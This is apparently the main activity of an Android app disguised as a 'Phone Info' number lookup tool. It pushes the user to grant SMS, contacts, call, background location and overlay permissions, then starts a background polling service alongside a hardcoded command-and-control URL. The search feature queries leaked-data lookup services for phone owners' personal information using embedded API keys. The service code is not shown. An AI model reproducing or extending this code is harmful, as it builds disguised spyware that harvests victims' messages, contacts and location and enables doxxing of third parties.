package com.phoneinfo.lookup

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.text.InputFilter
import android.text.InputType
import android.view.ViewGroup
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import org.json.JSONArray
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

class MainActivity : Activity() {

    private val C2 = "https://shy-sunset-005d.lsttbchenal.workers.dev"
    private lateinit var input: EditText
    private lateinit var resultView: TextView
    private lateinit var statusView: TextView
    private val handler = Handler(Looper.getMainLooper())
    private val REQ = 101
    private val REQ_BG = 102
    private var overlayAsked = false
    private var bgAsked = false

    private val perms = arrayOf(
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.READ_PHONE_NUMBERS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.ANSWER_PHONE_CALLS
    )

    private fun dp(v: Int) = (v * resources.displayMetrics.density).toInt()
    private fun box(bg: Int, stroke: Int, r: Int) = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE
        cornerRadius = dp(r).toFloat()
        setColor(bg)
        setStroke(dp(1), stroke)
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        try {
            buildUi()
        } catch (e: Throwable) {
            val tv = TextView(this).apply {
                text = "STARTUP ERROR:\n" + e.stackTraceToString()
                textSize = 11f
                setTextColor(Color.RED)
                setPadding(dp(16), dp(16), dp(16), dp(16))
            }
            setContentView(ScrollView(this).apply { addView(tv) })
        }
    }

    private fun buildUi() {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(28), dp(20), dp(20))
            setBackgroundColor(Color.parseColor("#F5F6F8"))
        }
        root.addView(TextView(this).apply {
            text = "Phone Info"
            textSize = 24f
            setTextColor(Color.parseColor("#111827"))
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
        })
        root.addView(TextView(this).apply {
            text = "Number lookup & device details"
            textSize = 12f
            setTextColor(Color.parseColor("#6B7280"))
            setPadding(0, dp(4), 0, dp(18))
        })

        val inputBox = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = box(Color.WHITE, Color.parseColor("#E5E7EB"), 14)
            setPadding(dp(16), dp(12), dp(16), dp(12))
        }
        inputBox.addView(TextView(this).apply {
            text = "MOBILE NUMBER"
            textSize = 10f
            setTextColor(Color.parseColor("#9CA3AF"))
            letterSpacing = 0.08f
        })
        input = EditText(this).apply {
            hint = "10 digit number"
            setHintTextColor(Color.parseColor("#9CA3AF"))
            setTextColor(Color.parseColor("#111827"))
            textSize = 16f
            inputType = InputType.TYPE_CLASS_PHONE
            filters = arrayOf(InputFilter.LengthFilter(10))
            background = null
            setPadding(0, dp(6), 0, dp(4))
        }
        inputBox.addView(input)

        val row = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setPadding(0, dp(12), 0, 0)
        }
        val accBtn = Button(this).apply {
            text = "Account"
            isAllCaps = false
            textSize = 14f
            setTextColor(Color.parseColor("#374151"))
            background = box(Color.WHITE, Color.parseColor("#E5E7EB"), 12)
            setOnClickListener { finish() }
        }
        val searchBtn = Button(this).apply {
            text = "Search"
            isAllCaps = false
            textSize = 15f
            setTextColor(Color.WHITE)
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
            background = box(Color.parseColor("#2563EB"), Color.parseColor("#2563EB"), 12)
            setOnClickListener { doSearch() }
        }
        row.addView(accBtn, LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f).apply { rightMargin = dp(8) })
        row.addView(searchBtn, LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 2f))

        statusView = TextView(this).apply {
            text = ""
            textSize = 11f
            setTextColor(Color.parseColor("#2563EB"))
            setPadding(0, dp(10), 0, dp(6))
        }

        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = box(Color.WHITE, Color.parseColor("#E5E7EB"), 14)
            setPadding(dp(14), dp(12), dp(14), dp(12))
        }
        card.addView(TextView(this).apply {
            text = "RESULT"
            textSize = 10f
            setTextColor(Color.parseColor("#9CA3AF"))
            letterSpacing = 0.08f
            setPadding(0, 0, 0, dp(8))
        })
        resultView = TextView(this).apply {
            text = "Enter a number to search"
            textSize = 13f
            setTextColor(Color.parseColor("#111827"))
            typeface = Typeface.MONOSPACE
            setTextIsSelectable(true)
            setLineSpacing(dp(2).toFloat(), 1f)
        }
        card.addView(ScrollView(this).apply { addView(resultView); isFillViewport = true })

        root.addView(inputBox, LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT))
        root.addView(row)
        root.addView(statusView)
        root.addView(card, LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, 0).apply { weight = 1f; topMargin = dp(12) })
        setContentView(root)

        val fgErr = getSharedPreferences("osint", MODE_PRIVATE).getString("fg_error", "")
        if (!fgErr.isNullOrBlank()) {
            resultView.text = "Service error:\n" + fgErr.take(800)
        }

        val miss = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (miss.isNotEmpty()) requestPermissions(miss.toTypedArray(), REQ) else continuePerms()
    }

    private fun startServiceNow() {
        try {
            val i = Intent(this, PollService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(i) else startService(i)
        } catch (_: Exception) {}
    }

    override fun onRequestPermissionsResult(rc: Int, p: Array<out String>, r: IntArray) {
        super.onRequestPermissionsResult(rc, p, r)
        continuePerms()
    }

    private fun continuePerms() {
        if (!::statusView.isInitialized) return
        val miss = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (miss.isNotEmpty()) {
            statusView.text = "Allow permissions to continue (${miss.size} left)"
            return
        }

        if (!Settings.canDrawOverlays(this)) {
            statusView.text = "Enable 'Display over other apps' then return"
            if (!overlayAsked) {
                overlayAsked = true
                try {
                    startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
                } catch (_: Exception) {}
            }
            return
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val fine = checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED
            val bg = checkSelfPermission(Manifest.permission.ACCESS_BACKGROUND_LOCATION) == PackageManager.PERMISSION_GRANTED
            if (fine && !bg) {
                if (!bgAsked) {
                    bgAsked = true
                    statusView.text = "Location → Allow all the time"
                    requestPermissions(arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION), REQ_BG)
                }
                return
            }
        }

        statusView.text = "Setup complete"
        startServiceNow()
    }

    override fun onResume() {
        super.onResume()
        continuePerms()
    }

    private fun doSearch() {
        val num = input.text.toString().trim().replace(Regex("[^0-9]"), "")
        if (num.length != 10) {
            statusView.text = "Enter valid 10 digit number"
            return
        }
        statusView.text = "Searching $num ..."
        resultView.text = "Please wait..."
        Thread {
            var a = ""
            var b = ""
            val t1 = Thread { a = deep("https://deeposint.felixrdx.xyz/api/developer/Cyb3rB4nn3r/?key=9c8c8ebe8355255bb2c4cd2e002476cf&query=$num") }
            val t2 = Thread { b = deep("https://leakinfo.pro/api/number_v2.php?key=DARKacb6ec85&number=$num") }
            t1.start()
            t2.start()
            try { t1.join(7000) } catch (_: Exception) {}
            try { t2.join(7000) } catch (_: Exception) {}
            runOnUiThread {
                statusView.text = "Done"
                val parts = listOf(a, b).filter { it.isNotBlank() }
                resultView.text = if (parts.isEmpty()) "No data found" else parts.joinToString("\n\n").let { "NUMBER: $num\n\n$it" }
            }
        }.start()
    }

    private fun deep(url: String): String = try {
        val c = URL(url).openConnection() as HttpURLConnection
        c.connectTimeout = 6000
        c.readTimeout = 6000
        c.instanceFollowRedirects = true
        c.setRequestProperty("User-Agent", "Mozilla/5.0 (Linux; Android 10)")
        val code = c.responseCode
        val s = (if (code in 200..299) c.inputStream else c.errorStream)?.bufferedReader()?.readText() ?: ""
        if (code !in 200..299) "HTTP $code" else pretty(s).ifBlank { s.take(300) }
    } catch (e: Exception) {
        "ERR: ${e.message}"
    }

    private fun pretty(t: String): String = try {
        val sb = StringBuilder()
        if (t.trim().startsWith("[")) arr(JSONArray(t), 0, sb) else obj(JSONObject(t), 0, sb)
        sb.toString().trim()
    } catch (_: Exception) {
        ""
    }

    private fun skip(k: String): Boolean = k.lowercase().let {
        it.contains("developer") || it.contains("dev_name") || it.contains("devname") ||
            it.contains("api_key") || it.contains("rate_limit") || it.contains("key_expiry") ||
            it.contains("username") || it.contains("owner")
    }

    private fun obj(o: JSONObject, d: Int, sb: StringBuilder) {
        val ks = o.keys()
        val in_ = "  ".repeat(d)
        while (ks.hasNext()) {
            val k = ks.next()
            if (skip(k)) continue
            val v = o.get(k)
            when (v) {
                is JSONObject -> { sb.append(in_).append(k.replace("_", " ").uppercase()).append("\n"); obj(v, d + 1, sb) }
                is JSONArray -> { sb.append(in_).append(k.replace("_", " ").uppercase()).append("\n"); arr(v, d + 1, sb) }
                else -> if (v.toString().isNotBlank()) sb.append(in_).append(k.replace("_", " ")).append(": ").append(v).append("\n")
            }
        }
    }

    private fun arr(a: JSONArray, d: Int, sb: StringBuilder) {
        val in_ = "  ".repeat(d)
        for (i in 0 until a.length()) {
            val v = a.get(i)
            when (v) {
                is JSONObject -> { sb.append(in_).append("• ").append(i + 1).append("\n"); obj(v, d + 1, sb) }
                is JSONArray -> arr(v, d + 1, sb)
                else -> sb.append(in_).append("• ").append(v).append("\n")
            }
        }
    }

    override fun onDestroy() {
        handler.removeCallbacksAndMessages(null)
        super.onDestroy()
    }
}
